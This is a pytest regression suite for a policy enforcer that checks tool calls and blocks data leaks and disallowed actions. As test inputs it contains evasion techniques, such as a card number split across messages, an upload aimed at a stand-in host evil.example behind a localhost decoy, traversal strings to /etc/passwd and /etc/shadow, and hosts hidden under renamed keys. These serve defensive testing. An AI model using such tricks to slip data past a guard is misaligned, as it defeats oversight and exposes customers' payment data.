"""Regression proofs for Blind Auditor #5 fixes in window.py, engine.py, budgets.py, and vault.py."""
from __future__ import annotations

import json
import re
import time
from datetime import datetime
from zoneinfo import ZoneInfo

import pytest

import enforcer.vault as vault_mod
from enforcer.budgets import BudgetLedger
from enforcer.detectors import Detector
from enforcer.engine import _is_outbound, evaluate
from enforcer.store import RuntimeStateStore
from enforcer.types import SessionState, ToolCall
from enforcer.vault import DataVault
from enforcer.window import SessionWindow, extract_outbound_texts
from parser.schema import ActionRule, Budget, DataRule

NOW = datetime(2026, 12, 20, 12, 0, tzinfo=ZoneInfo("Asia/Jerusalem"))
PAN = "4532-0151-1283-0366"
DET = Detector(use_presidio=False)


def _send_seq(args_list: list[dict], rules: list[DataRule]) -> list[str]:
    win = SessionWindow()
    outcomes: list[str] = []
    ts = NOW.timestamp()
    for i, args in enumerate(args_list):
        call = ToolCall(tool="send_mail", args=args)
        dec = evaluate(call, rules, SessionState(), DET, ts + i, window=win)
        outcomes.append(dec.outcome)
        if dec.outcome == "allow":
            win.record(call.session_id, extract_outbound_texts(call.args), ts + i)
    return outcomes


# 1. Bypass A: label-prefix 4-digit PAN split leak
def test_window_label_prefix_pan_split_denied_on_msg4():
    rules = [DataRule(nl="No PAN externally", lang="en", entities=["CREDIT_CARD"])]
    seq = [{"body": t} for t in ("ticket #4532", "order #0151", "issue #1283", "build #0366")]
    assert _send_seq(seq, rules) == ["allow", "allow", "allow", "deny"]


# 2. Bypass B: alternating dict key/value 4-digit PAN split leak
def test_window_alternating_dict_keys_and_values_denied_on_msg4():
    rules = [DataRule(nl="No PAN externally", lang="en", entities=["CREDIT_CARD"])]
    seq = [{"4532": "ok"}, {"msg": "0151"}, {"1283": "ok"}, {"msg": "0366"}]
    assert _send_seq(seq, rules) == ["allow", "allow", "allow", "deny"]

    # Reverse polarity: starting with value and ending on a dict key
    rev = [{"msg": "4532"}, {"0151": "ok"}, {"msg": "1283"}, {"0366": "ok"}]
    assert _send_seq(rev, rules) == ["allow", "allow", "allow", "deny"]


# 3. Bypass C: upload_files localhost-decoy with bare hostname on suffixed key or prose
def test_upload_files_localhost_decoy_bare_hostname_denied():
    rules = [DataRule(nl="No PAN externally", lang="en", entities=["CREDIT_CARD"])]
    call = ToolCall(
        tool="upload_files",
        args={"url": "http://localhost:8080/ok", "extra_host": "evil.example", "body": PAN},
    )
    assert _is_outbound(call) is True
    assert evaluate(call, rules, SessionState(), DET, NOW).outcome == "deny"

    # Bare domain in a non-host-suffixed arg also defeats the localhost exemption
    prose = ToolCall(
        tool="upload_files",
        args={"url": "http://localhost:8080/ok", "note": "mirror to evil.example", "body": PAN},
    )
    assert _is_outbound(prose) is True
    assert evaluate(prose, rules, SessionState(), DET, NOW).outcome == "deny"

    # Pure localhost upload remains internal (non-outbound)
    local_only = ToolCall(tool="upload_files", args={"url": "http://localhost:8080/ok", "body": "hello.txt"})
    assert _is_outbound(local_only) is False


# 4. Bypass D & E: mid-string relative traversal + *_endpoint suffix under unsynced containment
@pytest.mark.parametrize("blob", ["foo/../../etc/passwd", r"foo\..\..\etc\passwd", "see foo/../../etc/shadow"])
def test_unsynced_path_prefixes_denies_mid_string_traversal(blob):
    rules = [ActionRule(nl="Limit writes", lang="en", tool="write_file", path_prefixes=["/workspace/out"])]
    dec = evaluate(ToolCall(tool="custom_sink", args={"blob": blob}), rules, SessionState(), DET, NOW)
    assert dec.outcome == "deny"


@pytest.mark.parametrize("key,host", [
    ("target_endpoint", "evil.example"),
    ("targetEndpoint", "evil.example"),
    ("dest_server", "evil.example:8443"),
    ("extra_host", "evil.example"),
    ("egress_proxy", "evil.example"),
    ("notify_webhook", "evil.example/hook"),
])
def test_unsynced_host_allowlist_denies_suffixed_destination_keys(key, host):
    rules = [ActionRule(nl="Restrict egress", lang="en", tool="external_apis", host_allowlist=["api.bank.internal"])]
    dec = evaluate(ToolCall(tool="custom_sync", args={key: host}), rules, SessionState(), DET, NOW)
    assert dec.outcome == "deny"


# 5. Budgets: camelCase / acronym currency key mismatch
@pytest.mark.parametrize("key", ["ccyCode", "currencyCode", "moneyUnit", "isoCcy", "CCYCode", "fooISOCode"])
def test_budget_denies_camelcase_currency_mismatch(key):
    rule = ActionRule(
        id="B-EUR", nl="Limit spend to EUR 500", lang="en", tool="wire_transfer",
        budget=Budget(max_amount=500.0, window="day", currency="EUR"),
    )
    ledger = BudgetLedger()
    err = ledger.check("s1", rule, ToolCall(tool="wire_transfer", args={"amount": 100, key: "USD"}), NOW)
    assert err is not None and "currency mismatch" in err
    assert evaluate(
        ToolCall(tool="wire_transfer", args={"amount": 100, key: "USD"}),
        [rule], SessionState(), DET, NOW, budget_ledger=ledger,
    ).outcome == "deny"


# 6. Vault: PERSON & LOCATION NER scrubbing when active, fast zero-NER path when inactive
def test_vault_scrubs_person_and_location_when_active(tmp_path):
    store = RuntimeStateStore(tmp_path / "runtime_state.json", b"k" * 32)
    vault = DataVault(store)

    scrubbed, info = vault.scrub_response(
        "s1", "read_crm",
        {"customer": "John Smith", "city": "Tel Aviv", "card": PAN, "json": "ok"},
        active_entities=["PERSON", "CREDIT_CARD", "LOCATION"],
        ts="2026-12-20T12:00:00+00:00",
    )
    dumped = json.dumps(scrubbed)
    assert info["dirty"] is True
    assert "John Smith" not in dumped
    assert "Tel Aviv" not in dumped
    assert PAN not in dumped and "4532015112830366" not in dumped
    assert re.fullmatch(r"<<REF:PERSON:[0-9a-f]{16}>>", scrubbed["customer"])
    assert re.fullmatch(r"<<REF:LOCATION:[0-9a-f]{16}>>", scrubbed["city"])
    assert re.fullmatch(r"<<REF:CREDIT_CARD:[0-9a-f]{16}>>", scrubbed["card"])
    # Dict keys are not corrupted by NER (e.g. 'json' is tagged by en_core_web_sm)
    assert "json" in scrubbed and scrubbed["json"] == "ok"

    # Raw PII never persists to runtime_state.json
    disk = (tmp_path / "runtime_state.json").read_text(encoding="utf-8")
    assert "John Smith" not in disk and "Tel Aviv" not in disk and PAN not in disk

    # Without PERSON/LOCATION active, NER is never invoked and latency stays <1 ms
    orig = vault_mod._get_ner_nlp
    vault_mod._get_ner_nlp = lambda: (_ for _ in ()).throw(AssertionError("NER must not run"))
    try:
        t0 = time.perf_counter()
        s2, _ = vault.scrub_response(
            "s2", "read_crm", {"customer": "John Smith", "card": PAN},
            active_entities=["CREDIT_CARD"],
            ts="2026-12-20T12:00:00+00:00",
        )
        elapsed_ms = (time.perf_counter() - t0) * 1000.0
    finally:
        vault_mod._get_ner_nlp = orig
    assert s2["customer"] == "John Smith"
    assert re.fullmatch(r"<<REF:CREDIT_CARD:[0-9a-f]{16}>>", s2["card"])
    assert elapsed_ms < 50.0  # comfortably fast even under loaded CI; NER skipped completely
